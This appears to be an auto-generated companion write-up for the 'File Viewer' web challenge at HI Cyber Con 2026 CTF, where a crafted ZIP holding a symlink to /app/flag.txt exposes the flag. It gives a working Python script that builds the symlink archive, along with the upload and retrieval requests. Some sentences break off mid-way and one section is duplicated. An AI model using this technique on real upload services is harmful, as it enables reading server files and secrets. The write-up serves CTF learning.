# File Viewer — Web CTF Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E56188A7B326C806`
> Repository: ushoxa/HI-Cyber-Con-2026-CTF
> Original path: Web/File Viewer/File Viewer.md
> Source: https://github.com/ushoxa/HI-Cyber-Con-2026-CTF/blob/5a244e972dd80965ae1d786de3661c334351a04e/Web/File%20Viewer/File%20Viewer.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `file_upload`
**Platform:** HI Cyber Con 2026 CTF
**Difficulty:** 

## Description

Upload a file and explore the results. Challenge URL: https://file-viewer-77f6e74246b1.chall.hiddeninvestigations.net The challenge provides a simple web application called Zip Checker. Users can upload ZIP archives, view their contents, and access extracted files through generated URLs. Our objective was to discover a vulnerability that would allow us to retrieve the flag stored on the server.

## Concept

The next step was to determine whether the application safely handled potentially malicious ZIP entries. We investigated several attack vectors: ZIP path traversal (Zip Slip) Command injection through filenames Template injection Symbolic links pointing outside the extraction directory The command-injection tests did not reveal execution, and direct traversal requests returned HTTP 404. However, testing symbolic links produced interesting results. A ZIP file can contain symbolic-link entries rather than ordinary files. A symbolic link references another path on the filesystem. If the server extracts such an entry and follows the symbolic link while serving it, an attacker may be able to read

## Objective

Reproduce the documented solution for File Viewer — Web CTF Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 2. Reconnaissance
- 4. Exploitation
- 4. Exploitation (command 2)

## Tools

python, file

## Phases

### recon: 2. Reconnaissance

Visiting the website revealed a file-upload form. The application accepts ZIP archives and processes them using the following endpoint: The uploaded file is provided through the file field. After uploading a normal ZIP archive containing hello.txt, the application returned a page listing the extracted file. The generated file URL followed this structure: For example: Opening this URL returned the original file contents. This demonstrated that uploaded archive members were being made accessible t

Documented artifact:
POST /analyze
Content-Type: multipart/form-data

**Expected:** //hello.txt
...
/fa17fe78b6e30989aadf38cabfc6673f/hello.txt

### exploitation: 4. Exploitation

We created a malicious ZIP archive containing symbolic links to several possible flag locations. The most important entry was: The ZIP symlink can be constructed using Python's zipfile module: Here: create_system = 3 identifies the entry as using Unix filesystem metadata. stat.S_IFLNK marks the archive entry as a symbolic link. /app/flag.txt is the target path encoded as the symlink contents. We uploaded this archive through the application's /analyze endpoint. The application successfully proce

```python
import zipfile
import stat

with zipfile.ZipFile("exploit.zip", "w") as z:
    info = zipfile.ZipInfo("links/flag.txt")

    info.create_system = 3

    info.external_attr = (
        stat.S_IFLNK | 0o777
    ) << 16

    z.writestr(info, "/app/flag.txt")
```

**Expected:** links/probe_03.txt -> /app/flag.txt
...
HTTP 200 OK
Content-Type: text/plain; charset=utf-8

<REDACTED_FLAG>

### exploitation: 4. Exploitation (command 2)

We created a malicious ZIP archive containing symbolic links to several possible flag locations. The most important entry was: The ZIP symlink can be constructed using Python's zipfile module: Here: create_system = 3 identifies the entry as using Unix filesystem metadata. stat.S_IFLNK marks the archive entry as a symbolic link. /app/flag.txt is the target path encoded as the symlink contents. We uploaded this archive through the application's /analyze endpoint. The application successfully proce

Documented artifact:
GET //links/probe_03.txt

**Expected:** links/probe_03.txt -> /app/flag.txt
...
HTTP 200 OK
Content-Type: text/plain; charset=utf-8

<REDACTED_FLAG>

## Source

- Repository: `ushoxa/HI-Cyber-Con-2026-CTF`
- Path: `Web/File Viewer/File Viewer.md`
- Commit: `5a244e972dd80965ae1d786de3661c334351a04e`
- URL: https://github.com/ushoxa/HI-Cyber-Con-2026-CTF/blob/5a244e972dd80965ae1d786de3661c334351a04e/Web/File%20Viewer/File%20Viewer.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
